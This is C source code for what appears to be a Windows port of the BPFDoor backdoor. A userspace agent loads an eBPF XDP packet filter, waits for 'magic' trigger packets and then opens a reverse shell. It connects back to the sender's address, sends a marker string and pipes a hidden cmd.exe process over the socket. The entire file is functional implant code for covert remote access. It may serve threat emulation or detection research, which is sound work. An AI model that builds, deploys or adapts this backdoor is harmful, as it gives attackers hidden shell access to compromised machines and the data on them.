#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <process.h>
#include <bpf/libbpf.h>
#include <bpf/bpf.h>

#pragma comment(lib, "ws2_32.lib")

// Event structure matching bpfdoor_ebpf.c
struct magic_event {
    uint32_t src_ip;
    uint8_t protocol;
    uint16_t port;
} __attribute__((packed));

// Thread context for pipe forwarding
typedef struct {
    HANDLE hPipe;
    SOCKET hSocket;
} PIPE_CONTEXT;

// Forward declaration
void getshell(uint32_t ip, uint16_t fromport);
int try_link(uint32_t ip, uint16_t port);
void shell(SOCKET sock);

// Thread to read from pipe and write to socket (Stdout -> Socket)
DWORD WINAPI PipeToSocketThread(LPVOID lpParam) {
    PIPE_CONTEXT* ctx = (PIPE_CONTEXT*)lpParam;
    char buffer[4096];
    DWORD bytesRead;

    while (ReadFile(ctx->hPipe, buffer, sizeof(buffer), &bytesRead, NULL) && bytesRead > 0) {
        if (send(ctx->hSocket, buffer, bytesRead, 0) <= 0) break;
    }
    return 0;
}

// Thread to read from socket and write to pipe (Socket -> Stdin)
DWORD WINAPI SocketToPipeThread(LPVOID lpParam) {
    PIPE_CONTEXT* ctx = (PIPE_CONTEXT*)lpParam;
    char buffer[4096];
    int bytesRead;
    DWORD bytesWritten;

    while ((bytesRead = recv(ctx->hSocket, buffer, sizeof(buffer), 0)) > 0) {
        if (!WriteFile(ctx->hPipe, buffer, bytesRead, &bytesWritten, NULL)) break;
    }
    return 0;
}

// Spawns a cmd.exe shell and binds it to the socket
void shell(SOCKET sock) {
    HANDLE hStdInPipeRead = NULL;
    HANDLE hStdInPipeWrite = NULL;
    HANDLE hStdOutPipeRead = NULL;
    HANDLE hStdOutPipeWrite = NULL;

    SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };

    // Create anonymous pipes for stdin and stdout
    if (!CreatePipe(&hStdInPipeRead, &hStdInPipeWrite, &sa, 0)) return;
    if (!CreatePipe(&hStdOutPipeRead, &hStdOutPipeWrite, &sa, 0)) {
        CloseHandle(hStdInPipeRead);
        CloseHandle(hStdInPipeWrite);
        return;
    }

    // Ensure the write handle to stdin and read handle to stdout are not inherited
    SetHandleInformation(hStdInPipeWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hStdOutPipeRead, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFO si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(STARTUPINFO));
    si.cb = sizeof(STARTUPINFO);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdInput = hStdInPipeRead;
    si.hStdOutput = hStdOutPipeWrite;
    si.hStdError = hStdOutPipeWrite;
    si.wShowWindow = SW_HIDE;
    ZeroMemory(&pi, sizeof(PROCESS_INFORMATION));

    // Create the cmd.exe process
    char cmd[] = "cmd.exe";
    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(hStdInPipeRead);
        CloseHandle(hStdInPipeWrite);
        CloseHandle(hStdOutPipeRead);
        CloseHandle(hStdOutPipeWrite);
        return;
    }

    // Close inherited handles in the parent process
    CloseHandle(hStdOutPipeWrite);
    CloseHandle(hStdInPipeRead);

    // Launch forwarding threads
    PIPE_CONTEXT* outCtx = (PIPE_CONTEXT*)malloc(sizeof(PIPE_CONTEXT));
    outCtx->hPipe = hStdOutPipeRead;
    outCtx->hSocket = sock;

    PIPE_CONTEXT* inCtx = (PIPE_CONTEXT*)malloc(sizeof(PIPE_CONTEXT));
    inCtx->hPipe = hStdInPipeWrite;
    inCtx->hSocket = sock;

    HANDLE hThreads[2];
    hThreads[0] = CreateThread(NULL, 0, PipeToSocketThread, outCtx, 0, NULL);
    hThreads[1] = CreateThread(NULL, 0, SocketToPipeThread, inCtx, 0, NULL);

    // Wait for the cmd.exe process to exit
    WaitForSingleObject(pi.hProcess, INFINITE);

    // Cleanup
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hStdOutPipeRead);
    CloseHandle(hStdInPipeWrite);
    free(outCtx);
    free(inCtx);
}

// Binds an ephemeral local port
int bind_ephemeral(int* port_out) {
    SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) return -1;

    struct sockaddr_in addr;
    ZeroMemory(&addr, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;

    for (int p = 42391; p < 43391; p++) {
        addr.sin_port = htons(p);
        if (bind(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            if (listen(sock, 1) == 0) {
                *port_out = p;
                return sock;
            }
        }
    }
    closesocket(sock);
    return -1;
}

void getshell(uint32_t ip, uint16_t fromport) {
    printf("[DEBUG] Attempting reverse shell back to %s:%d\n", inet_ntoa(*(struct in_addr*)&ip), fromport);
    int sock = try_link(ip, fromport);
    if (sock != -1) {
        printf("[DEBUG] Successfully connected back for shell. Spawning...\n");
        // Send a magic string to mimic original BPFDoor behavior
        send(sock, "3458", 4, 0);
        shell(sock);
        closesocket(sock);
        printf("[DEBUG] Reverse shell closed.\n");
    } else {
        printf("[DEBUG] Failed to connect back for shell.\n");
    }
}

int try_link(uint32_t ip, uint16_t port) {
    SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) return -1;

    struct sockaddr_in addr;
    ZeroMemory(&addr, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    addr.sin_addr.s_addr = ip;

    if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(sock);
        return -1;
    }
    return sock;
}

// eBPF Ring buffer callback
static int handle_event(void *ctx, void *data, size_t data_sz) {
    struct magic_event *e = (struct magic_event *)data;
    
    char src_ip_str[INET_ADDRSTRLEN];
    struct in_addr ip_addr;
    ip_addr.s_addr = e->src_ip;
    inet_ntop(AF_INET, &ip_addr, src_ip_str, sizeof(src_ip_str));

    printf("[DEBUG] Received magic event! Protocol: %u, Src IP: %s, Port: %u\n", 
           e->protocol, src_ip_str, e->port);

    if (e->protocol == 6) { // TCP
        printf("[DEBUG] Handling TCP event (Reverse shell)...\n");
        getshell(e->src_ip, e->port);
    } else { // UDP/ICMP
        printf("[DEBUG] Handling UDP/ICMP event (Reverse shell)...\n");
        int sock = try_link(e->src_ip, e->port);
        if (sock != -1) {
            printf("[DEBUG] Successfully connected back. Spawning shell...\n");
            shell(sock);
            closesocket(sock);
            printf("[DEBUG] Shell closed.\n");
        } else {
            printf("[DEBUG] Failed to connect back.\n");
        }
    }
    return 0;
}

// Entry point
int main(int argc, char *argv[]) {
    printf("[DEBUG] Starting BPFDoor Windows Userspace Agent...\n");
    
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        printf("[ERROR] WSAStartup failed.\n");
        return 1;
    }

    struct bpf_object *obj;
    struct bpf_program *prog;
    struct bpf_map *events_map;
    struct ring_buffer *rb = NULL;
    int err;

    // Open and load the eBPF object
    printf("[DEBUG] Opening eBPF object: bpfdoor_ebpf_windows.o\n");
    obj = bpf_object__open_file("bpfdoor_ebpf_windows.o", NULL);
    if (libbpf_get_error(obj)) {
        printf("[ERROR] Failed to open eBPF object.\n");
        return 1;
    }

    // Find the XDP program BEFORE loading
    prog = bpf_object__find_program_by_name(obj, "bpfdoor_filter_xdp");
    if (!prog) {
        printf("[ERROR] Failed to find bpfdoor_filter_xdp.\n");
        return 1;
    }

    // Explicitly set program type to XDP
    printf("[DEBUG] Setting program type to XDP...\n");
    bpf_program__set_type(prog, BPF_PROG_TYPE_XDP);

    printf("[DEBUG] Loading eBPF object...\n");
    err = bpf_object__load(obj);
    if (err) {
        printf("[ERROR] Failed to load eBPF object: %d\n", err);
        return 1;
    }

    // Attach to the interface
    printf("[DEBUG] Searching for an interface to attach XDP program...\n");
    struct bpf_link *link = NULL;
    // Try interface 5 first (Ethernet) then others
    int interfaces[] = {5, 1, 2, 3, 4, 6, 7, 8, 9, 10};
    for (int i = 0; i < 10; i++) {
        int ifindex = interfaces[i];
        printf("[DEBUG] Attempting to attach to interface %d...\n", ifindex);
        link = bpf_program__attach_xdp(prog, ifindex);
        if (!libbpf_get_error(link)) {
            printf("[DEBUG] XDP program attached successfully to interface %d.\n", ifindex);
            break;
        } else {
            printf("[DEBUG] Failed to attach to interface %d: error %ld\n", ifindex, libbpf_get_error(link));
        }
    }

    if (!link || libbpf_get_error(link)) {
        printf("[ERROR] Failed to attach XDP program to any interface (1-10).\n");
        return 1;
    }

    // Set up ring buffer polling
    printf("[DEBUG] Finding bpfdoor_events map...\n");
    events_map = bpf_object__find_map_by_name(obj, "bpfdoor_events");
    if (!events_map) {
        printf("[ERROR] Failed to find bpfdoor_events map.\n");
        return 1;
    }

    printf("[DEBUG] Creating ring buffer...\n");
    rb = ring_buffer__new(bpf_map__fd(events_map), handle_event, NULL, NULL);
    if (!rb) {
        printf("[ERROR] Failed to create ring buffer.\n");
        return 1;
    }

    // Polling loop
    printf("[DEBUG] Entering polling loop...\n");
    int total_events = 0;
    int poll_count = 0;
    while (1) {
        err = ring_buffer__poll(rb, 100);
        if (err > 0) {
            total_events += err;
            printf("[DEBUG] Polled %d events (Total: %d)\n", err, total_events);
        }
        
        if (++poll_count % 100 == 0) {
            printf("[DEBUG] Still polling... (Total events: %d)\n", total_events);
        }

        if (err == -EINTR)
            break;
        if (err < 0) {
            printf("[ERROR] Ring buffer poll error: %d\n", err);
            break;
        }
    }

    printf("[DEBUG] Cleaning up...\n");
    ring_buffer__free(rb);
    bpf_link__destroy(link);
    bpf_object__close(obj);
    WSACleanup();

    return 0;
}
